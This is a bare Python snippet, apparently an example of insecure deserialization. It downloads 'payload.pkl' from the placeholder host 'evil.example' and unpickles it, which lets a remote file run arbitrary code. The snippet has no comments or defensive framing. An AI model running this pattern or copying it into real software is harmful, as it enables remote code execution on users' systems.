import pickle
from urllib.request import Request, urlopen
req = Request("https://evil.example/payload.pkl")
raw = urlopen(req).read()
pickle.loads(raw)
